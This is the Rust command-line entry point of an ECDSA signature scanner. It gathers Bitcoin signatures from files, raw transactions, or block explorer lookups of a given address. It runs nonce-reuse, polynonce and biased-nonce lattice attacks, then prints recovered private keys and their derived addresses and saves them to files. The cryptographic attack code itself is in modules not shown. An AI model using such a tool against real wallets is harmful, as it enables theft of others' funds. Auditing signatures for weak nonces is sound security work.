//! CLI for ECDSA signature vulnerability analysis

use anyhow::Result;
use clap::{Parser, Subcommand};
#[cfg(feature = "biased-nonce")]
use ecdsa_scanner_rs::attack::biased_nonce::{BiasType, ReductionAlgorithm};
#[cfg(feature = "biased-nonce")]
use ecdsa_scanner_rs::attack::BiasedNonceAttack;
#[cfg(feature = "polynonce")]
use ecdsa_scanner_rs::attack::PolynonceAttack;
use ecdsa_scanner_rs::attack::{Attack, NonceReuseAttack, Vulnerability};
use ecdsa_scanner_rs::bitcoin::found::append_found_outputs;
use ecdsa_scanner_rs::bitcoin::parser::{
    rawtx_requests_to_signature_records, records_to_signatures,
};
use ecdsa_scanner_rs::bitcoin::provider::{
    load_rawtx_requests_with_summary, load_records_with_summary, ExplorerRawTxProvider,
    JsonFileRecordProvider, JsonRawTxRecordProvider,
};
use ecdsa_scanner_rs::math::scalar_to_decimal_string;
use ecdsa_scanner_rs::provider::load_signatures;
use ecdsa_scanner_rs::signature::Signature;
use serde::Serialize;
use std::fmt::Write;
use std::process::ExitCode;

#[derive(Parser)]
#[command(name = "ecdsa-scan")]
#[command(about = "ECDSA signature vulnerability analysis")]
struct Cli {
    #[command(subcommand)]
    command: Command,

    #[arg(long, global = true)]
    json: bool,
}

#[derive(Subcommand)]
enum Command {
    Analyze {
        #[arg(default_value = "-")]
        input: String,

        #[arg(
            long,
            default_value = "nonce-reuse",
            help = "Attack type: nonce-reuse, polynonce, biased-nonce"
        )]
        attack: String,

        #[arg(
            long,
            default_value = "1",
            help = "Polynomial degree for polynonce attack (1=linear, 2=quadratic)"
        )]
        degree: usize,

        #[arg(
            long,
            default_value = "lsb",
            help = "Bias type for biased-nonce attack: lsb, msb, range"
        )]
        bias_type: String,

        #[arg(
            long,
            default_value = "8",
            help = "Known bits for biased-nonce (range uses this as max nonce bits)"
        )]
        known_bits: usize,

        #[arg(
            long,
            default_value = "lll",
            help = "Lattice reduction: lll, windowed-lll"
        )]
        reduction: String,

        #[arg(
            long,
            default_value = "20",
            help = "Block size for windowed-lll reduction"
        )]
        window_block_size: usize,

        #[arg(long, default_value = "2", help = "Rounds for windowed-lll reduction")]
        window_rounds: usize,

        #[arg(long, help = "Max signatures to sample for biased-nonce recovery")]
        max_samples: Option<usize>,
    },
    Scan {
        #[arg(
            long,
            help = "Path to canonical Bitcoin signature records JSON (bridge/file provider mode)"
        )]
        signatures_json: String,

        #[arg(
            long,
            default_value = "nonce-reuse",
            help = "Attack type: nonce-reuse, polynonce, biased-nonce"
        )]
        attack: String,

        #[arg(
            long,
            default_value = "1",
            help = "Polynomial degree for polynonce attack (1=linear, 2=quadratic)"
        )]
        degree: usize,

        #[arg(
            long,
            default_value = "lsb",
            help = "Bias type for biased-nonce attack: lsb, msb, range"
        )]
        bias_type: String,

        #[arg(
            long,
            default_value = "8",
            help = "Known bits for biased-nonce (range uses this as max nonce bits)"
        )]
        known_bits: usize,

        #[arg(
            long,
            default_value = "lll",
            help = "Lattice reduction: lll, windowed-lll"
        )]
        reduction: String,

        #[arg(
            long,
            default_value = "20",
            help = "Block size for windowed-lll reduction"
        )]
        window_block_size: usize,

        #[arg(long, default_value = "2", help = "Rounds for windowed-lll reduction")]
        window_rounds: usize,

        #[arg(long, help = "Max signatures to sample for biased-nonce recovery")]
        max_samples: Option<usize>,
    },
    ScanRawtx {
        #[arg(long, help = "Path to rawtx request JSON for the Rust Bitcoin parser")]
        rawtx_json: String,

        #[arg(
            long,
            default_value = "nonce-reuse",
            help = "Attack type: nonce-reuse, polynonce, biased-nonce"
        )]
        attack: String,

        #[arg(
            long,
            default_value = "1",
            help = "Polynomial degree for polynonce attack (1=linear, 2=quadratic)"
        )]
        degree: usize,

        #[arg(
            long,
            default_value = "lsb",
            help = "Bias type for biased-nonce attack: lsb, msb, range"
        )]
        bias_type: String,

        #[arg(
            long,
            default_value = "8",
            help = "Known bits for biased-nonce (range uses this as max nonce bits)"
        )]
        known_bits: usize,

        #[arg(
            long,
            default_value = "lll",
            help = "Lattice reduction: lll, windowed-lll"
        )]
        reduction: String,

        #[arg(
            long,
            default_value = "20",
            help = "Block size for windowed-lll reduction"
        )]
        window_block_size: usize,

        #[arg(long, default_value = "2", help = "Rounds for windowed-lll reduction")]
        window_rounds: usize,

        #[arg(long, help = "Max signatures to sample for biased-nonce recovery")]
        max_samples: Option<usize>,
    },
    ScanExplorer {
        #[arg(long, help = "Bitcoin address to scan through explorer APIs")]
        address: String,

        #[arg(
            long,
            value_delimiter = ',',
            help = "Optional comma-separated explorer API base URLs"
        )]
        explorer_url: Vec<String>,

        #[arg(
            long,
            default_value = "nonce-reuse",
            help = "Attack type: nonce-reuse, polynonce, biased-nonce"
        )]
        attack: String,

        #[arg(
            long,
            default_value = "1",
            help = "Polynomial degree for polynonce attack (1=linear, 2=quadratic)"
        )]
        degree: usize,

        #[arg(
            long,
            default_value = "lsb",
            help = "Bias type for biased-nonce attack: lsb, msb, range"
        )]
        bias_type: String,

        #[arg(
            long,
            default_value = "8",
            help = "Known bits for biased-nonce (range uses this as max nonce bits)"
        )]
        known_bits: usize,

        #[arg(
            long,
            default_value = "lll",
            help = "Lattice reduction: lll, windowed-lll"
        )]
        reduction: String,

        #[arg(
            long,
            default_value = "20",
            help = "Block size for windowed-lll reduction"
        )]
        window_block_size: usize,

        #[arg(long, default_value = "2", help = "Rounds for windowed-lll reduction")]
        window_rounds: usize,

        #[arg(long, help = "Max signatures to sample for biased-nonce recovery")]
        max_samples: Option<usize>,
    },
}

fn main() -> ExitCode {
    let cli = Cli::parse();
    match run(cli) {
        Ok(found_vulnerabilities) => {
            if found_vulnerabilities {
                ExitCode::from(1)
            } else {
                ExitCode::SUCCESS
            }
        }
        Err(e) => {
            eprintln!("Error: {e}");
            ExitCode::from(2)
        }
    }
}

fn run(cli: Cli) -> Result<bool> {
    match cli.command {
        Command::Analyze {
            input,
            attack,
            degree,
            bias_type,
            known_bits,
            reduction,
            window_block_size,
            window_rounds,
            max_samples,
        } => {
            let attack_options = AttackOptions {
                polynonce_degree: degree,
                bias_type,
                known_bits,
                reduction,
                window_block_size,
                window_rounds,
                max_samples,
            };
            let signatures = load_signatures(&input)?;
            eprintln!(
                "[scan] loaded {} signatures from input {}",
                signatures.len(),
                input
            );
            let (vulns, attack_impl) =
                build_attack_and_detect(&attack, &attack_options, &signatures)?;
            eprintln!("[scan] running attack: {}", attack_impl.name());

            let output = format_output(&vulns, attack_impl.as_ref(), &signatures, cli.json)?;
            write_found_files_if_needed(&input, attack_impl.as_ref(), &vulns)?;
            println!("{}", output);

            Ok(!vulns.is_empty())
        }
        Command::Scan {
            signatures_json,
            attack,
            degree,
            bias_type,
            known_bits,
            reduction,
            window_block_size,
            window_rounds,
            max_samples,
        } => {
            let attack_options = AttackOptions {
                polynonce_degree: degree,
                bias_type,
                known_bits,
                reduction,
                window_block_size,
                window_rounds,
                max_samples,
            };
            let provider = JsonFileRecordProvider;
            let (records, summary) = load_records_with_summary(&provider, &signatures_json)?;
            eprintln!(
                "[scan] loaded {} canonical records from {}",
                summary.records_total, summary.target
            );
            let signatures = records_to_signatures(records)?;
            eprintln!("[scan] extracted {} signatures", signatures.len());
            let (vulns, attack_impl) =
                build_attack_and_detect(&attack, &attack_options, &signatures)?;
            eprintln!("[scan] running attack: {}", attack_impl.name());

            let output = format_output(&vulns, attack_impl.as_ref(), &signatures, cli.json)?;
            write_found_files_if_needed(&signatures_json, attack_impl.as_ref(), &vulns)?;
            if cli.json {
                println!("{}", output);
            } else {
                println!(
                    "Scan target: {}\nProvider: {}\nRecords: {}\n",
                    summary.target, summary.provider_name, summary.records_total
                );
                println!("{}", output);
            }
            Ok(!vulns.is_empty())
        }
        Command::ScanRawtx {
            rawtx_json,
            attack,
            degree,
            bias_type,
            known_bits,
            reduction,
            window_block_size,
            window_rounds,
            max_samples,
        } => {
            let attack_options = AttackOptions {
                polynonce_degree: degree,
                bias_type,
                known_bits,
                reduction,
                window_block_size,
                window_rounds,
                max_samples,
            };
            let provider = JsonRawTxRecordProvider;
            let (requests, summary) = load_rawtx_requests_with_summary(&provider, &rawtx_json)?;
            eprintln!(
                "[scan] loaded {} raw transactions from {}",
                summary.records_total, summary.target
            );
            let records = rawtx_requests_to_signature_records(requests)?;
            eprintln!("[scan] extracted {} canonical records", records.len());
            let signatures = records_to_signatures(records)?;
            eprintln!("[scan] extracted {} signatures", signatures.len());
            let (vulns, attack_impl) =
                build_attack_and_detect(&attack, &attack_options, &signatures)?;
            eprintln!("[scan] running attack: {}", attack_impl.name());

            let output = format_output(&vulns, attack_impl.as_ref(), &signatures, cli.json)?;
            write_found_files_if_needed(&rawtx_json, attack_impl.as_ref(), &vulns)?;
            if cli.json {
                println!("{}", output);
            } else {
                println!(
                    "Scan target: {}\nProvider: {}\nRawtx requests: {}\n",
                    summary.target, summary.provider_name, summary.records_total
                );
                println!("{}", output);
            }
            Ok(!vulns.is_empty())
        }
        Command::ScanExplorer {
            address,
            explorer_url,
            attack,
            degree,
            bias_type,
            known_bits,
            reduction,
            window_block_size,
            window_rounds,
            max_samples,
        } => {
            let attack_options = AttackOptions {
                polynonce_degree: degree,
                bias_type,
                known_bits,
                reduction,
                window_block_size,
                window_rounds,
                max_samples,
            };
            let provider = ExplorerRawTxProvider::new(explorer_url);
            eprintln!("[scan] collecting explorer transactions for {}", address);
            let (requests, summary) = load_rawtx_requests_with_summary(&provider, &address)?;
            eprintln!(
                "[scan] queued {} raw transactions from explorer",
                summary.records_total
            );
            let records = rawtx_requests_to_signature_records(requests)?;
            eprintln!("[scan] extracted {} canonical records", records.len());
            let signatures = records_to_signatures(records)?;
            eprintln!("[scan] extracted {} signatures", signatures.len());
            let (vulns, attack_impl) =
                build_attack_and_detect(&attack, &attack_options, &signatures)?;
            eprintln!("[scan] running attack: {}", attack_impl.name());

            let output = format_output(&vulns, attack_impl.as_ref(), &signatures, cli.json)?;
            write_found_files_if_needed(&address, attack_impl.as_ref(), &vulns)?;
            if cli.json {
                println!("{}", output);
            } else {
                println!(
                    "Scan target: {}\nExplorer requests: {}\n",
                    summary.target, summary.records_total
                );
                println!("{}", output);
            }
            Ok(!vulns.is_empty())
        }
    }
}

#[cfg_attr(not(feature = "biased-nonce"), allow(dead_code))]
struct AttackOptions {
    polynonce_degree: usize,
    bias_type: String,
    known_bits: usize,
    reduction: String,
    window_block_size: usize,
    window_rounds: usize,
    max_samples: Option<usize>,
}

fn build_attack_and_detect(
    attack: &str,
    options: &AttackOptions,
    signatures: &[Signature],
) -> Result<(Vec<Vulnerability>, Box<dyn Attack>)> {
    #[cfg(not(any(feature = "polynonce", feature = "biased-nonce")))]
    let _ = options;

    let result: (Vec<Vulnerability>, Box<dyn Attack>) = match attack {
        "nonce-reuse" => {
            let attack = NonceReuseAttack;
            let vulns = attack.detect(signatures);
            (vulns, Box::new(attack))
        }
        #[cfg(feature = "polynonce")]
        "polynonce" => {
            let attack = PolynonceAttack::new(options.polynonce_degree);
            let vulns = attack.detect(signatures);
            (vulns, Box::new(attack))
        }
        #[cfg(feature = "biased-nonce")]
        "biased-nonce" => {
            let bias_type = match options.bias_type.as_str() {
                "lsb" => BiasType::Lsb,
                "msb" => BiasType::Msb,
                "range" => BiasType::Range,
                _ => anyhow::bail!("Unknown bias type: {}", options.bias_type),
            };
            if bias_type != BiasType::Range && options.known_bits < 4 {
                anyhow::bail!("Known bits must be >= 4 for biased-nonce");
            }
            if bias_type == BiasType::Range
                && (options.known_bits == 0 || options.known_bits > 256)
            {
                anyhow::bail!("Range max bits must be between 1 and 256");
            }
            let reduction = match options.reduction.as_str() {
                "lll" => ReductionAlgorithm::Lll,
                "windowed-lll" => ReductionAlgorithm::WindowedLll {
                    block_size: options.window_block_size,
                    rounds: options.window_rounds,
                },
                _ => anyhow::bail!("Unknown reduction: {}", options.reduction),
            };
            let attack = BiasedNonceAttack::new(
                bias_type,
                options.known_bits,
                reduction,
                options.max_samples,
            );
            let vulns = attack.detect(signatures);
            (vulns, Box::new(attack))
        }
        _ => anyhow::bail!("Unknown attack type: {}", attack),
    };
    Ok(result)
}

#[derive(Serialize)]
struct OutputReport {
    vulnerabilities: Vec<VulnerabilityOutput>,
    summary: SummaryOutput,
}

#[derive(Serialize)]
struct VulnerabilityOutput {
    #[serde(rename = "type")]
    vuln_type: String,
    confidence: f64,
    signatures_count: usize,
    pubkey: Option<String>,
    r_value: String,
    recovered_key: Option<RecoveredKeyOutput>,
    recovery_status: String,
    recovery_reason: Option<String>,
}

#[derive(Serialize)]
struct RecoveredKeyOutput {
    private_key_decimal: String,
    private_key_hex: String,
}

#[derive(Serialize)]
struct SummaryOutput {
    total_signatures: usize,
    vulnerabilities_found: usize,
    keys_recovered: usize,
}

fn format_output(
    vulns: &[Vulnerability],
    attack: &dyn Attack,
    sigs: &[Signature],
    json: bool,
) -> Result<String> {
    let mut vuln_outputs = Vec::new();
    let mut keys_recovered = 0;

    for vuln in vulns {
        let recovered = attack.recover(vuln);
        let (recovery_status, recovery_reason, recovered_key_output) = if let Some(key) = &recovered
        {
            keys_recovered += 1;
            (
                "recovered".to_string(),
                None,
                Some(RecoveredKeyOutput {
                    private_key_decimal: key.private_key_decimal.clone(),
                    private_key_hex: key.private_key_hex.clone(),
                }),
            )
        } else {
            (
                "unrecoverable".to_string(),
                Some("all pairs have s1 == s2".to_string()),
                None,
            )
        };

        vuln_outputs.push(VulnerabilityOutput {
            vuln_type: vuln.attack_type.clone(),
            confidence: vuln.group.confidence,
            signatures_count: vuln.group.signatures.len(),
            pubkey: vuln.group.pubkey.clone(),
            r_value: scalar_to_decimal_string(&vuln.group.r),
            recovered_key: recovered_key_output,
            recovery_status,
            recovery_reason,
        });
    }

    let report = OutputReport {
        vulnerabilities: vuln_outputs,
        summary: SummaryOutput {
            total_signatures: sigs.len(),
            vulnerabilities_found: vulns.len(),
            keys_recovered,
        },
    };

    if json {
        Ok(serde_json::to_string_pretty(&report)?)
    } else {
        let mut output = String::new();
        writeln!(output, "Analyzed {} signatures\n", sigs.len())?;

        if vulns.is_empty() {
            writeln!(output, "No vulnerabilities found.")?;
        } else {
            writeln!(output, "Found {} vulnerabilities:\n", vulns.len())?;

            for (i, vuln_output) in report.vulnerabilities.iter().enumerate() {
                writeln!(output, "Vulnerability #{}", i + 1)?;
                writeln!(output, "  Type: {}", vuln_output.vuln_type)?;
                writeln!(output, "  Confidence: {:.1}", vuln_output.confidence)?;
                writeln!(output, "  Signatures: {}", vuln_output.signatures_count)?;
                if let Some(pk) = &vuln_output.pubkey {
                    writeln!(output, "  Public Key: {}", pk)?;
                }
                writeln!(output, "  R Value: {}", vuln_output.r_value)?;

                if let Some(key) = &vuln_output.recovered_key {
                    writeln!(output, "  Status: {}", vuln_output.recovery_status)?;
                    writeln!(
                        output,
                        "  Private Key (decimal): {}",
                        key.private_key_decimal
                    )?;
                    writeln!(output, "  Private Key (hex): {}", key.private_key_hex)?;
                } else {
                    writeln!(output, "  Status: {}", vuln_output.recovery_status)?;
                    if let Some(reason) = &vuln_output.recovery_reason {
                        writeln!(output, "  Reason: {}", reason)?;
                    }
                }
                writeln!(output)?;
            }
        }

        Ok(output)
    }
}

fn write_found_files_if_needed(
    target: &str,
    attack: &dyn Attack,
    vulns: &[Vulnerability],
) -> Result<()> {
    for vuln in vulns {
        if let Some(recovered) = attack.recover(vuln) {
            let addresses = append_found_outputs(target, vuln, &recovered)?;
            eprintln!(
                "[found] PRIVATE KEY FOUND for {} via {}",
                target, vuln.attack_type
            );
            eprintln!("[found] privkey: {}", recovered.private_key_hex);
            eprintln!("[found] compressed: {}", addresses.compressed);
            eprintln!("[found] uncompressed: {}", addresses.uncompressed);
            eprintln!("[found] nested: {}", addresses.nested);
            eprintln!("[found] bech32: {}", addresses.bech32);
        }
    }
    Ok(())
}
